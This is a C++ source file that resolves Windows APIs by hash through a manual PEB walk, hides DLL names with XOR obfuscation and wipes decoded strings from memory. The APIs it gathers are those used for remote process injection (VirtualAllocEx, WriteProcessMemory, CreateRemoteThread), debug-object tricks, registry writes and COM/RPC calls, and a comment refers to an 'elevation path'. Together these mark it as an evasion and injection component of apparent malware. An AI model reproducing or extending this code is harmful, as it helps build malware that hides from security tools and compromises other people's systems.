#include "api_table.h"

#include <winternl.h>

#include <cstddef>
#include <cwchar>
#include <iterator>

#include "xor_strings.h"

namespace {

enum RbColor : unsigned char { kRed, kBlack };

struct RbNode {
    DWORD key;
    FARPROC value;
    RbNode* left;
    RbNode* right;
    RbNode* parent;
    RbColor color;
};

struct ApiModule {
    HMODULE handle;
    RbNode* root;
};

using GetProcAddressFn = FARPROC(WINAPI*)(HMODULE, LPCSTR);

struct LdrDataTableEntry {
    LIST_ENTRY inLoadOrderLinks;
    LIST_ENTRY inMemoryOrderLinks;
    LIST_ENTRY inInitializationOrderLinks;
    PVOID dllBase;
    PVOID entryPoint;
    ULONG sizeOfImage;
    UNICODE_STRING fullDllName;
    UNICODE_STRING baseDllName;
};

constexpr size_t kNodeCapacity = 128;
constexpr size_t kModuleCapacity = 8;

RbNode g_nodePool[kNodeCapacity];
size_t g_poolIndex = 0;
RbNode g_sentinel = {0, nullptr, nullptr, nullptr, nullptr, kBlack};
ApiModule g_modules[kModuleCapacity]{};
size_t g_moduleCount = 0;

RbNode* Nil() {
    return &g_sentinel;
}

RbNode* AllocateNode(DWORD key, FARPROC value) {
    if (g_poolIndex >= kNodeCapacity) {
        return nullptr;
    }

    RbNode* node = &g_nodePool[g_poolIndex++];
    node->key = key;
    node->value = value;
    node->left = Nil();
    node->right = Nil();
    node->parent = Nil();
    node->color = kRed;
    return node;
}

void RotateLeft(RbNode*& root, RbNode* node) {
    RbNode* child = node->right;
    node->right = child->left;
    if (child->left != Nil()) {
        child->left->parent = node;
    }

    child->parent = node->parent;
    if (node->parent == Nil()) {
        root = child;
    } else if (node == node->parent->left) {
        node->parent->left = child;
    } else {
        node->parent->right = child;
    }

    child->left = node;
    node->parent = child;
}

void RotateRight(RbNode*& root, RbNode* node) {
    RbNode* child = node->left;
    node->left = child->right;
    if (child->right != Nil()) {
        child->right->parent = node;
    }

    child->parent = node->parent;
    if (node->parent == Nil()) {
        root = child;
    } else if (node == node->parent->right) {
        node->parent->right = child;
    } else {
        node->parent->left = child;
    }

    child->right = node;
    node->parent = child;
}

void InsertFixup(RbNode*& root, RbNode* node) {
    while (node->parent->color == kRed) {
        if (node->parent == node->parent->parent->left) {
            RbNode* uncle = node->parent->parent->right;
            if (uncle->color == kRed) {
                node->parent->color = kBlack;
                uncle->color = kBlack;
                node->parent->parent->color = kRed;
                node = node->parent->parent;
            } else {
                if (node == node->parent->right) {
                    node = node->parent;
                    RotateLeft(root, node);
                }

                node->parent->color = kBlack;
                node->parent->parent->color = kRed;
                RotateRight(root, node->parent->parent);
            }
        } else {
            RbNode* uncle = node->parent->parent->left;
            if (uncle->color == kRed) {
                node->parent->color = kBlack;
                uncle->color = kBlack;
                node->parent->parent->color = kRed;
                node = node->parent->parent;
            } else {
                if (node == node->parent->left) {
                    node = node->parent;
                    RotateRight(root, node);
                }

                node->parent->color = kBlack;
                node->parent->parent->color = kRed;
                RotateLeft(root, node->parent->parent);
            }
        }
    }

    root->color = kBlack;
}

RbNode* Search(RbNode* root, DWORD key) {
    RbNode* current = root;
    while (current != Nil()) {
        if (key == current->key) {
            return current;
        }

        current = (key < current->key) ? current->left : current->right;
    }

    return Nil();
}

bool Insert(RbNode*& root, DWORD key, FARPROC value) {
    RbNode* existing = Search(root, key);
    if (existing != Nil()) {
        existing->value = value;
        return true;
    }

    RbNode* node = AllocateNode(key, value);
    if (node == nullptr) {
        return false;
    }

    RbNode* parent = Nil();
    RbNode* current = root;
    while (current != Nil()) {
        parent = current;
        current = (key < current->key) ? current->left : current->right;
    }

    node->parent = parent;
    if (parent == Nil()) {
        root = node;
    } else if (key < parent->key) {
        parent->left = node;
    } else {
        parent->right = node;
    }

    InsertFixup(root, node);
    return true;
}

FARPROC ResolveByHash(
    HMODULE module,
    DWORD targetHash,
    GetProcAddressFn getProcAddress) {
    if (module == nullptr) {
        return nullptr;
    }

    BYTE* base = reinterpret_cast<BYTE*>(module);
    IMAGE_DOS_HEADER* dosHeader = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
        return nullptr;
    }

    IMAGE_NT_HEADERS* ntHeaders = reinterpret_cast<IMAGE_NT_HEADERS*>(base + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
        return nullptr;
    }

    const IMAGE_DATA_DIRECTORY& exportData =
        ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    const DWORD exportRva = exportData.VirtualAddress;
    const DWORD exportSize = exportData.Size;
    if (exportRva == 0) {
        return nullptr;
    }

    IMAGE_EXPORT_DIRECTORY* exportDirectory = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(base + exportRva);
    DWORD* names = reinterpret_cast<DWORD*>(base + exportDirectory->AddressOfNames);
    WORD* ordinals = reinterpret_cast<WORD*>(base + exportDirectory->AddressOfNameOrdinals);
    DWORD* functions = reinterpret_cast<DWORD*>(base + exportDirectory->AddressOfFunctions);

    for (DWORD index = 0; index < exportDirectory->NumberOfNames; ++index) {
        const char* functionName = reinterpret_cast<const char*>(base + names[index]);
        if (HashDjb2(functionName) == targetHash) {
            const DWORD functionRva = functions[ordinals[index]];
            if (getProcAddress != nullptr) {
                FARPROC resolved = getProcAddress(module, functionName);
                if (resolved != nullptr) {
                    return resolved;
                }
            }

            const DWORD exportEnd = exportRva + exportSize;
            if (functionRva < exportRva || functionRva >= exportEnd) {
                return reinterpret_cast<FARPROC>(base + functionRva);
            }
            return nullptr;
        }
    }

    return nullptr;
}

void InsertIntoTree(RbNode*& root, DWORD hash, FARPROC address) {
    if (address != nullptr) {
        Insert(root, hash, address);
    }
}

bool FindOrAddModule(HMODULE module, size_t& moduleIndex) {
    if (module == nullptr) {
        return false;
    }

    for (size_t index = 0; index < g_moduleCount; ++index) {
        if (g_modules[index].handle == module) {
            moduleIndex = index;
            return true;
        }
    }

    if (g_moduleCount >= kModuleCapacity) {
        return false;
    }

    moduleIndex = g_moduleCount;
    g_modules[g_moduleCount].handle = module;
    g_modules[g_moduleCount].root = Nil();
    ++g_moduleCount;
    return true;
}

bool ResolveModule(
    HMODULE module,
    const DWORD* hashes,
    size_t hashCount,
    bool requireAll,
    GetProcAddressFn getProcAddress) {
    size_t moduleIndex = 0;
    if (!FindOrAddModule(module, moduleIndex)) {
        return false;
    }

    ApiModule& entry = g_modules[moduleIndex];
    for (size_t index = 0; index < hashCount; ++index) {
        FARPROC address = ResolveByHash(module, hashes[index], getProcAddress);
        if (address == nullptr && requireAll) {
            return false;
        }
        InsertIntoTree(entry.root, hashes[index], address);
    }

    return true;
}

bool LoadAndResolveModule(
    const auto& encodedName,
    const DWORD* hashes,
    size_t hashCount,
    bool requireAll) {
    const auto loadLibraryW = ResolveApi<decltype(&LoadLibraryW)>(H_LoadLibraryW);
    const auto getSystemDirectoryW =
        ResolveApi<decltype(&GetSystemDirectoryW)>(H_GetSystemDirectoryW);
    const auto getProcAddress = ResolveApi<GetProcAddressFn>(H_GetProcAddress);
    if (loadLibraryW == nullptr ||
        getSystemDirectoryW == nullptr ||
        getProcAddress == nullptr) {
        return false;
    }

    wchar_t moduleName[32];
    wchar_t systemDirectory[MAX_PATH];
    wchar_t modulePath[MAX_PATH * 2];
    encodedName.Decode(moduleName);
    if (getSystemDirectoryW(systemDirectory, MAX_PATH) == 0) {
        SecureWipe(moduleName);
        return false;
    }

    swprintf_s(modulePath, L"%s\\%s", systemDirectory, moduleName);
    HMODULE module = loadLibraryW(modulePath);
    SecureWipe(moduleName);
    SecureWipe(systemDirectory);
    SecureWipe(modulePath);
    return ResolveModule(module, hashes, hashCount, requireAll, getProcAddress);
}

HMODULE GetKernel32FromPeb() {
#ifdef _M_X64
    PEB* peb = reinterpret_cast<PEB*>(__readgsqword(0x60));
#else
    PEB* peb = reinterpret_cast<PEB*>(__readfsdword(0x30));
#endif
    if (peb == nullptr || peb->Ldr == nullptr) {
        return nullptr;
    }

    PEB_LDR_DATA* ldr = peb->Ldr;
    LIST_ENTRY* head = &ldr->InMemoryOrderModuleList;
    LIST_ENTRY* current = head->Flink;

    while (current != head) {
        LdrDataTableEntry* entry =
            CONTAINING_RECORD(current, LdrDataTableEntry, inMemoryOrderLinks);
        if (entry->baseDllName.Buffer != nullptr &&
            entry->baseDllName.Length >= 12 * sizeof(wchar_t)) {
            const wchar_t* name = entry->baseDllName.Buffer;
            if ((name[0] == L'K' || name[0] == L'k') &&
                (name[1] == L'E' || name[1] == L'e') &&
                name[6] == L'3' &&
                name[7] == L'2' &&
                name[8] == L'.' &&
                (name[9] == L'D' || name[9] == L'd')) {
                return reinterpret_cast<HMODULE>(entry->dllBase);
            }
        }

        current = current->Flink;
    }

    return nullptr;
}

}  // namespace

bool InitializeApiTable() {
    HMODULE kernel32 = GetKernel32FromPeb();
    if (kernel32 == nullptr) {
        return false;
    }

    g_poolIndex = 0;
    g_moduleCount = 0;

    constexpr DWORD kernel32RequiredHashes[] = {
        H_GetProcAddress,
        H_LoadLibraryW,
        H_LoadLibraryA,
        H_GetSystemDirectoryW,
        H_CreateToolhelp32Snapshot,
        H_Process32FirstW,
        H_Process32NextW,
        H_CloseHandle,
        H_OpenProcess,
        H_VirtualAllocEx,
        H_WriteProcessMemory,
        H_CreateRemoteThread,
        H_WaitForSingleObject,
    };

    constexpr DWORD kernel32OptionalHashes[] = {
        H_GetModuleHandleW,
        H_GetModuleFileNameW,
        H_VirtualFreeEx,
        H_GetCurrentProcess,
        H_GetWindowsDirectoryW,
        H_CreateProcessW,
        H_WaitForDebugEvent,
        H_ContinueDebugEvent,
        H_TerminateProcess,
        H_CreateEventW,
        H_InitializeProcThreadAttributeList,
        H_UpdateProcThreadAttribute,
        H_DeleteProcThreadAttributeList,
        H_Sleep,
        H_GetProcessHeap,
        H_HeapAlloc,
        H_HeapFree,
        H_LocalAlloc,
        H_LocalFree,
        H_GetLastError,
    };

    constexpr DWORD advapi32Hashes[] = {
        H_OpenProcessToken,
        H_GetTokenInformation,
        H_RegOpenKeyExW,
        H_RegQueryValueExW,
        H_RegSetValueExW,
        H_RegDeleteValueW,
        H_RegCloseKey,
        H_CreateWellKnownSid,
    };

    constexpr DWORD user32Hashes[] = {
        H_SendMessageTimeoutW,
    };

    constexpr DWORD combaseHashes[] = {
        H_CoInitializeEx,
        H_CoUninitialize,
        H_CoGetObject,
        H_CoCreateInstance,
    };

    // CoGetObject is exported by ole32.dll on Windows 11 25H2; combase.dll
    // exports CoInitializeEx/CoCreateInstance but not CoGetObject, so a
    // combase-only lookup resolves the COM bootstrap and then leaves the
    // elevation path with api_missing. Resolve the same name from ole32 too.
    constexpr DWORD ole32Hashes[] = {
        H_CoGetObject,
    };

    constexpr DWORD oleaut32Hashes[] = {
        H_SysAllocString,
        H_SysFreeString,
    };

    constexpr DWORD rpcrt4Hashes[] = {
        H_RpcStringBindingComposeW,
        H_RpcBindingFromStringBindingW,
        H_RpcStringFreeW,
        H_RpcBindingFree,
        H_RpcBindingSetAuthInfoExW,
        H_RpcAsyncInitializeHandle,
        H_RpcAsyncCompleteCall,
    };

    constexpr DWORD ntdllHashes[] = {
        H_NtQueryInformationProcess,
        H_NtRemoveProcessDebug,
        H_NtDuplicateObject,
        H_DbgUiSetThreadDebugObject,
        H_RtlGetVersion,
    };

    FARPROC getProcAddressAddress =
        ResolveByHash(kernel32, H_GetProcAddress, nullptr);
    if (getProcAddressAddress == nullptr) {
        return false;
    }

    const auto getProcAddress =
        reinterpret_cast<GetProcAddressFn>(getProcAddressAddress);
    if (!ResolveModule(
            kernel32,
            kernel32RequiredHashes,
            std::size(kernel32RequiredHashes),
            true,
            getProcAddress)) {
        return false;
    }

    (void)ResolveModule(
        kernel32,
        kernel32OptionalHashes,
        std::size(kernel32OptionalHashes),
        false,
        getProcAddress);

    constexpr ObfuscatedAscii kAdvapi32{"advapi32.dll"};
    constexpr ObfuscatedAscii kUser32{"user32.dll"};
    constexpr ObfuscatedAscii kCombase{"combase.dll"};
    constexpr ObfuscatedAscii kOle32{"ole32.dll"};
    constexpr ObfuscatedAscii kOleaut32{"oleaut32.dll"};
    constexpr ObfuscatedAscii kRpcrt4{"rpcrt4.dll"};
    constexpr ObfuscatedAscii kNtdll{"ntdll.dll"};

    (void)LoadAndResolveModule(
        kAdvapi32, advapi32Hashes, std::size(advapi32Hashes), false);
    (void)LoadAndResolveModule(
        kUser32, user32Hashes, std::size(user32Hashes), false);
    (void)LoadAndResolveModule(
        kCombase, combaseHashes, std::size(combaseHashes), false);
    (void)LoadAndResolveModule(
        kOle32, ole32Hashes, std::size(ole32Hashes), false);
    (void)LoadAndResolveModule(
        kOleaut32, oleaut32Hashes, std::size(oleaut32Hashes), false);
    (void)LoadAndResolveModule(
        kRpcrt4, rpcrt4Hashes, std::size(rpcrt4Hashes), false);
    (void)LoadAndResolveModule(
        kNtdll, ntdllHashes, std::size(ntdllHashes), false);
    return true;
}

FARPROC LookupApi(ApiHash hash) {
    for (size_t index = 0; index < g_moduleCount; ++index) {
        RbNode* result = Search(g_modules[index].root, hash);
        if (result != Nil()) {
            return result->value;
        }
    }

    return nullptr;
}
